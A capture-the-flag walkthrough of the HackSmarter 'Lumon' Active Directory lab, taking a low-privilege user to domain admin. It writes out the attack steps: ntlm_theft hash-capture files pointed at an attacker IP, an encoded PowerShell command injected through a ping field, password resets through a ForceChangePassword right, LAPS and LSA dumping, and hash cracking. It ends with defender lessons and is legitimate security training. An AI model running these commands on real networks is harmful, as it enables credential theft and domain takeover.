# Lumon

> [!NOTE]
> - **Platform:** HackSmarter Labs
> - **Difficulty:** Medium
> - **OS:** Windows Server 2025 (Active Directory)
> - **Key Topics:** NTLM Relay, LAPS, BloodHound, ForceChangePassword ACE, Command Injection, LSA Dump

### Overview

Lumon Industries will soon be integrating a high-value employee into the organization. In accordance with internal security protocols, a comprehensive penetration test and internal access verification must be conducted prior to full onboarding.

For the purposes of this evaluation, you will be provided the assigned credentials and access permissions corresponding to the subject employee. Your objective is to assess the scope and boundaries of these permissions, ensuring compliance with all Lumon security standards and operational safeguards.

> [!IMPORTANT]
> **Starting Credentials:** hellyr:H3lenaR!2025

## Reconnaissance

### Step 1: Domain Controller Enumeration

I started with a full port scan against the domain controller.

```bash
$ nmap -p- -T4 -sC -sV -Pn 10.1.249.22 -o nmap_scan
```

```text
Starting Nmap 7.95 ( https://nmap.org ) at 2026-01-15 11:29 EST
Nmap scan report for DC01.lumons.hacksmarter (10.1.249.22)
Host is up (0.13s latency).
Not shown: 65512 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-01-15 16:38:39Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: lumons.hacksmarter, Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: lumons.hacksmarter, Site: Default-First-Site-Name)
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: lumons.hacksmarter, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      Microsoft Windows Active Directory LDAP (Domain: lumons.hacksmarter, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
9389/tcp  open  mc-nmf        .NET Message Framing
```

Key findings from the DC scan:

- Domain: `lumons.hacksmarter`
- Domain Controller: `DC01.lumons.hacksmarter`
- Windows Server 2025 Build 26100
- Standard AD services: Kerberos (88), LDAP (389/636), SMB (445), RDP (3389)

### Step 2: Intranet Server Enumeration

A second target was identified - an intranet server.

```bash
$ nmap -p- -T4 -sC -sV -Pn 10.1.118.95 -o nmap_scan
```

```text
Nmap scan report for 10.1.118.95
Host is up (0.13s latency).
Not shown: 65526 filtered tcp ports (no-response)
PORT      STATE SERVICE       VERSION
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-title: Did not follow redirect to https://intranet.lumons.hacksmarter/
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
443/tcp   open  ssl/http      Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
| ssl-cert: Subject: commonName=intranet.lumons.hacksmarter
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server Microsoft Terminal Services
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
```

Key findings from the Intranet scan:

- Hostname: `INTRANET.lumons.hacksmarter`
- Web server on ports 80/443 (IIS 10.0)
- WinRM available on port 5985
- SMB and RDP accessible

### Step 3: Credential Validation and Host Setup

I validated the provided credentials and generated hosts file entries for both targets.

```bash
$ nxc smb 10.1.249.22 -u hellyr -p 'H3lenaR!2025'
SMB         10.1.249.22     445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:lumons.hacksmarter) (signing:True) (SMBv1:None)
SMB         10.1.249.22     445    DC01             [+] lumons.hacksmarter\hellyr:H3lenaR!2025

$ nxc smb 10.1.249.22 -u hellyr -p 'H3lenaR!2025' --generate-hosts-file dc_host
$ cat dc_host
10.1.249.22     DC01.lumons.hacksmarter lumons.hacksmarter DC01
```

```bash
$ netexec smb 10.1.150.108 -u 'HELLYR' -p 'H3lenaR!2025' --generate-hosts-file intranet_host
SMB         10.1.150.108    445    INTRANET         [*] Windows 11 / Server 2025 Build 26100 x64 (name:INTRANET) (domain:lumons.hacksmarter) (signing:False) (SMBv1:None)
SMB         10.1.150.108    445    INTRANET         [+] lumons.hacksmarter\HELLYR:H3lenaR!2025

$ cat intranet_host
10.1.150.108     INTRANET.lumons.hacksmarter INTRANET
```

> [!NOTE]
> **Note:** SMB signing is **disabled** on the INTRANET server (`signing:False`), which makes it vulnerable to NTLM relay attacks.

## Intranet Enumeration

### Step 4: SMB Share Discovery

Enumerating SMB shares on the Intranet server revealed READ/WRITE access to a share called `MDRepo`.

```bash
$ netexec smb 10.1.150.108 -u 'HELLYR' -p 'H3lenaR!2025' --shares
SMB         10.1.150.108    445    INTRANET         [*] Enumerated shares
SMB         10.1.150.108    445    INTRANET         Share           Permissions     Remark
SMB         10.1.150.108    445    INTRANET         -----           -----------     ------
SMB         10.1.150.108    445    INTRANET         ADMIN$                          Remote Admin
SMB         10.1.150.108    445    INTRANET         C$                              Default share
SMB         10.1.150.108    445    INTRANET         IPC$            READ            Remote IPC
SMB         10.1.150.108    445    INTRANET         MDRepo          READ,WRITE
```

I connected to the share and downloaded all available files.

```bash
$ smbclient //INTRANET/MDRepo -U 'LUMONS.HACKSMARTER\HELLYR%H3lenaR!2025'
smb: \> dir
  .                                   D        0  Sat Jan 17 11:43:51 2026
  ..                                DHS        0  Sun Oct 12 12:40:05 2025
  Lumons Intranet.url                 A      131  Sun Oct 12 13:57:18 2025
  Lumons_International.pdf            A   539001  Sun Oct 12 15:01:45 2025

smb: \> prompt OFF
smb: \> mget *
getting file \Lumons Intranet.url of size 131 as Lumons Intranet.url (0.2 KiloBytes/sec)
getting file \Lumons_International.pdf of size 539001 as Lumons_International.pdf (345.8 KiloBytes/sec)
```

### Step 5: PDF Analysis - Intranet Documentation

The `.url` file did not contain any credentials. However, the PDF contained valuable information about the internal web server.

![PDF showing intranet portal information](../assets/lumon/image.png)

The document revealed that any domain user can access the portal, but only administrators can access the admin and terminal panels.

![Admin panel access requirements](../assets/lumon/image-1.png)

### Step 6: Web Directory Enumeration

I ran directory enumeration against the intranet web server.

```bash
$ feroxbuster -u https://intranet.lumons.hacksmarter -k -w /usr/share/wordlists/dirb/big.txt
```

```text
200      GET      194l      386w     4298c https://intranet.lumons.hacksmarter/login
302      GET        5l       22w      199c https://intranet.lumons.hacksmarter/ => https://intranet.lumons.hacksmarter/login
403      GET        5l       27w      213c https://intranet.lumons.hacksmarter/admin
302      GET        5l       22w      199c https://intranet.lumons.hacksmarter/home => https://intranet.lumons.hacksmarter/login
302      GET        5l       22w      199c https://intranet.lumons.hacksmarter/logout => https://intranet.lumons.hacksmarter/login
403      GET        5l       27w      213c https://intranet.lumons.hacksmarter/terminal
```

This confirmed the existence of `/admin` and `/terminal` endpoints mentioned in the PDF documentation. Both returned 403 Forbidden with the `hellyr` account.

I logged in with the provided credentials but found nothing useful - I couldn't access the admin-restricted resources.

![Login portal with limited access](../assets/lumon/image-2.png)

## BloodHound Enumeration

### Step 7: Active Directory Data Collection

To find a path for lateral movement, I collected LDAP data for [BloodHound](https://github.com/BloodHoundAD/BloodHound) analysis.

```bash
$ netexec ldap 10.1.132.246 -u 'HELLYR' -p 'H3lenaR!2025' --bloodhound --collection All --dns-server 10.1.132.246
LDAP        10.1.132.246    389    DC01             [+] lumons.hacksmarter\HELLYR:H3lenaR!2025
LDAP        10.1.132.246    389    DC01             Resolved collection methods: psremote, group, localadmin, container, trusts, dcom, session, adcs, objectprops, acl, rdp
LDAP        10.1.132.246    389    DC01             Done in 0M 29S
LDAP        10.1.132.246    389    DC01             Collecting ADCS data (CertiHound)...
LDAP        10.1.132.246    389    DC01             Found 33 certificate templates
LDAP        10.1.132.246    389    DC01             Found 1 Enterprise CAs
LDAP        10.1.132.246    389    DC01             Compressing output into /home/kali/.nxc/logs/DC01_10.1.132.246_2026-01-17_115904_bloodhound.zip
```

> [!TIP]
> **What is BloodHound?**
>
> BloodHound is an Active Directory reconnaissance tool that uses graph theory to reveal hidden attack paths. It collects data about AD relationships, permissions, and group memberships to identify privilege escalation opportunities.

### Step 8: Attack Path Analysis

The user `hellyr` had no outbound object controls. However, checking group memberships revealed another user called `MARKS` in the same group.

![Group membership showing MARKS user](../assets/lumon/image-3.png)

![MARKS user details](../assets/lumon/image-4.png)

`MARKS` is a high-value target because compromising this account allows dumping LAPS passwords. Further enumeration showed that the `LAPS ADMINS` group contained both Domain Admins and a user called `PETERK`, but `PETERK` was disabled.

![LAPS ADMINS group membership](../assets/lumon/image-5.png)

### Step 9: ForceChangePassword ACE Discovery

Checking the inbound object controls for user `MARKS` revealed that the `INTRANETSVC` service account has the `ForceChangePassword` ACE.

![ForceChangePassword ACE on MARKS](../assets/lumon/image-6.png)

> [!TIP]
> **What is ForceChangePassword?**
>
> This Active Directory ACE (Access Control Entry) allows a principal to reset another user's password without knowing the current password. This is a powerful privilege that can be abused for lateral movement.

Based on this analysis, I mapped out the theoretical attack chain:

```text
INTRANETSVC --> ForceChangePassword --> MARKS --> LAPS --> LOCAL ADMIN --> SAM/LSA DUMP --> DC COMPROMISE
```

## Exploitation - NTLM Hash Capture

Since I had READ/WRITE access to the `MDRepo` share, I decided to attempt a watering hole attack to capture NTLM hashes from users browsing the share.

> [!TIP]
> **What is a Watering Hole Attack?**
>
> In this context, placing malicious files on a shared folder that automatically trigger NTLM authentication back to an attacker-controlled server when users browse the folder.

### Step 10: Creating Malicious Files with ntlm_theft

I used [ntlm_theft](https://github.com/Greenwolf/ntlm_theft) to generate multiple file types that trigger NTLM authentication.

```bash
$ python3 ntlm_theft.py -g modern -s 10.200.30.12 -f meeting
```

Then I uploaded all generated files to the SMB share.

```bash
$ smbclient //INTRANET/MDRepo -U 'LUMONS.HACKSMARTER\HELLYR%H3lenaR!2025' -c "prompt off; mput meeting*"
putting file meeting-(stylesheet).xml as \meeting-(stylesheet).xml (0.1 kB/s)
putting file meeting.pdf as \meeting.pdf (0.9 kB/s)
putting file meeting-(externalcell).xlsx as \meeting-(externalcell).xlsx (11.5 kB/s)
putting file meeting.rtf as \meeting.rtf (0.2 kB/s)
...
```

### Step 11: Capturing NTLMv2 Hash

With [Responder](https://github.com/lgandx/Responder) running, I immediately captured a hash for user `harmonyc`.

![Captured NTLMv2 hash for harmonyc](../assets/lumon/image-7.png)

Referring back to the PDF, `harmonyc` should be an administrator of the web service.

![PDF showing harmonyc as admin](../assets/lumon/image-8.png)

### Step 12: Cracking the Hash

I cracked the NTLMv2 hash using [Hashcat](https://hashcat.net/hashcat/) with module 5600.

```bash
$ hashcat -m 5600 harmonyc.hash /usr/share/wordlists/rockyou.txt
```

![Cracked hash for harmonyc](../assets/lumon/image-9.png)

> [!IMPORTANT]
> **Credentials obtained:** HARMONYC:[REDACTED]

## Web Application Access

### Step 13: Admin Portal Login

With the admin credentials, I logged into the intranet portal successfully.

![Successful admin login](../assets/lumon/image-10.png)

### Step 14: Admin Panel Discovery

Enumerating the admin panel revealed two interesting functionalities:

#### 1. Command Injection via Ping Functionality

![Ping functionality in admin panel](../assets/lumon/image-11.png)

The ping functionality is running as the `intranetsvc` user. Compromising this would allow me to follow the planned attack chain.

> [!TIP]
> **What is Command Injection?**
>
> A vulnerability where user input is passed directly to system commands without proper sanitization, allowing attackers to execute arbitrary commands by injecting shell metacharacters like `;`, `|`, or `&&`.

#### 2. UNC Path Browser Functionality

![File share browser functionality](../assets/lumon/image-13.png)

This functionality allows browsing UNC paths, which can be abused to capture NTLM hashes.

## Compromising INTRANETSVC

### Step 15: Method 1: UNC Path Hash Capture

I used the file share browsing functionality to point to my attacker machine while running Responder.

![UNC path pointing to attacker](../assets/lumon/image-14.png)

![Captured INTRANETSVC NTLMv2 hash](../assets/lumon/image-15.png)

Using Hashcat with module 5600, I cracked the password.

![Cracked INTRANETSVC password](../assets/lumon/image-16.png)

> [!IMPORTANT]
> **Credentials obtained:** INTRANETSVC:[REDACTED]

### Step 16: Method 2: Command Injection (Alternative)

Alternatively, I could have used the ping command injection to force change the password directly. First, I encoded the PowerShell command to base64 to handle special characters.

```bash
$ echo -n "\$SecPassword = ConvertTo-SecureString 'NewP@ssw0rd123!' -AsPlainText -Force; Set-ADAccountPassword -Identity MarkS -Reset -NewPassword \$SecPassword" | iconv -t UTF-16LE | base64 -w 0
```

Then injected it via the ping functionality:

```text
127.0.0.1;powershell -enc JABTAGUAYwBQAGEAcwBzAHcAbwByAGQAIAA9ACAAQwBvAG4AdgBlAHIAdABUAG8ALQBTAGUAYwB1AHIAZQBTAHQAcgBpAG4AZwAgACcATgBlAHcAUABAAHMAcwB3ADAAcgBkADEAMgAzACEAJwAgAC0AQQBzAFAAbABhAGkAbgBUAGUAeAB0ACAALQBGAG8AcgBjAGUAOwAgAFMAZQB0AC0AQQBEAEEAYwBjAG8AdQBuAHQAUABhAHMAcwB3AG8AcgBkACAALQBJAGQAZQBuAHQAaQB0AHkAIABNAGEAcgBrAFMAIAAtAFIAZQBzAGUAdAAgAC0ATgBlAHcAUABhAHMAcwB3AG8AcgBkACAAJABTAGUAYwBQAGEAcwBzAHcAbwByAGQA
```

## Lateral Movement to MARKS

### Step 17: Force Changing MARKS Password

Using [bloodyAD](https://github.com/CravateRouge/bloodyAD), I leveraged the ForceChangePassword ACE to reset the MARKS password.

```bash
$ bloodyAD -u 'IntranetSvc' -p '[REDACTED]' --host DC01.lumons.hacksmarter set password 'MARKS' 'NewP@ssw0rd123!'
```

![Password change successful](../assets/lumon/image-17.png)

Validating access:

![Validated MARKS access](../assets/lumon/image-12.png)

## LAPS Password Extraction

### Step 18: Extracting LAPS Credentials

With MARKS compromised, I could now extract LAPS passwords using NetExec.

```bash
$ nxc ldap 10.1.132.246 -u MarkS -p 'NewP@ssw0rd123!' -M laps
```

![LAPS password extracted](../assets/lumon/image-18.png)

> [!TIP]
> **What is LAPS?**
>
> Local Administrator Password Solution (LAPS) is a Microsoft tool that manages local administrator passwords on domain-joined computers. Passwords are stored in Active Directory and can be retrieved by authorized users.

> [!IMPORTANT]
> **Credentials obtained:** localadmin:[REDACTED] (on INTRANET)

## Privilege Escalation on INTRANET

### Step 19: UAC Bypass via RDP

Due to UAC filtering, I couldn't use the local admin credentials for remote elevated access via WinRM/SMB. However, RDP access was available.

![UAC filtering blocking remote admin](../assets/lumon/image-19.png)

```bash
$ xfreerdp3 /v:INTRANET /u:localadmin /p:'[REDACTED]' +dynamic-resolution
```

### Step 20: User Flag

The user flag is located at `C:\Users\MarkS\Desktop`.

### Step 21: Adding MARKS to Local Administrators

I opened a CMD shell as administrator (accepting the UAC prompt) and added MARKS to the local Administrators group.

```text
> net localgroup Administrators MarkS /add
```

![MARKS added to Administrators](../assets/lumon/image-20.png)

## LSA Dump and Domain Admin Compromise

### Step 22: Dumping LSA Secrets

With local admin access, I dumped LSA secrets and found multiple DCC2 hashes, including one for Domain Admin `hellye`.

![LSA dump results](../assets/lumon/image-21.png)

![DCC2 hashes including hellye](../assets/lumon/image-22.png)

> [!TIP]
> **What are DCC2 Hashes?**
>
> Domain Cached Credentials version 2 (DCC2) are cached password hashes stored on domain-joined computers. They allow authentication when the domain controller is unreachable but can be cracked offline.

### Step 23: Cracking Domain Admin Hash

Using Hashcat with module 2100 (DCC2), I cracked the Domain Admin password.

```bash
$ hashcat -m 2100 hellye.hash /usr/share/wordlists/rockyou.txt
```

![Cracked Domain Admin password](../assets/lumon/image-23.png)

> [!IMPORTANT]
> **Credentials obtained:** hellye:[REDACTED] (Domain Admin)

### Step 24: Validating Domain Admin Access

![Domain Admin access confirmed](../assets/lumon/image-24.png)

## Root Flag

### Step 25: Domain Controller Access

I connected to the Domain Controller via RDP as the Domain Admin.

```bash
$ xfreerdp3 /v:10.1.132.246 /u:hellye /p:'[REDACTED]' +dynamic-resolution
```

The root flag is located at `C:\Users\Administrator\Desktop`.

## Attack Chain Summary

```text
hellyr (starting access)
    |
    v
SMB Share Enumeration --> MDRepo share with READ/WRITE
    |
    v
NTLM Theft via Watering Hole --> harmonyc hash captured
    |
    v
Web Admin Access --> Command Injection & UNC Path Browser discovered
    |
    v
INTRANETSVC hash captured via UNC Path --> Password cracked
    |
    v
ForceChangePassword ACE --> MARKS password reset
    |
    v
LAPS Password Extraction --> localadmin on INTRANET
    |
    v
RDP Access + LSA Dump --> DCC2 hash for hellye (Domain Admin)
    |
    v
Domain Admin Compromised --> DC01 Root Access
```

#### Detailed Steps:

1. **Initial Access** - Started with provided credentials for `hellyr`
2. **SMB Enumeration** - Discovered MDRepo share with READ/WRITE access
3. **NTLM Theft** - Placed malicious files on share, captured `harmonyc` hash
4. **Web Admin Access** - Used cracked credentials to access admin panel
5. **Service Account Compromise** - Captured `INTRANETSVC` hash via UNC path browser
6. **Lateral Movement** - Used ForceChangePassword ACE to reset `MARKS` password
7. **LAPS Extraction** - Retrieved local admin password for INTRANET server
8. **Privilege Escalation** - RDP access, LSA dump revealed Domain Admin `hellye` credentials
9. **Domain Compromise** - Full control of DC01 as Domain Admin

## Lessons Learned

### For Defenders

- Enable SMB signing on all servers to prevent NTLM relay attacks
- Audit file share permissions - avoid granting write access to sensitive shares
- Review ACEs like ForceChangePassword - restrict these to dedicated admin accounts
- Implement network segmentation to limit lateral movement opportunities
- Use Credential Guard to protect cached credentials from LSA dumps
- Monitor for suspicious authentication patterns (e.g., NTLM traffic to external IPs)
- Regularly audit LAPS access permissions

### For Pentesters

- Check SMB signing - disabled signing opens NTLM relay opportunities
- Writable shares are valuable for watering hole attacks with ntlm_theft
- BloodHound is essential for mapping AD attack paths, especially ACE abuse
- UNC path features in web apps can be exploited for hash capture
- DCC2 hashes from LSA dumps can reveal privileged account credentials
- Document the full attack chain for clear reporting

*Walkthrough by Zerotrace | HackSmarter Labs*
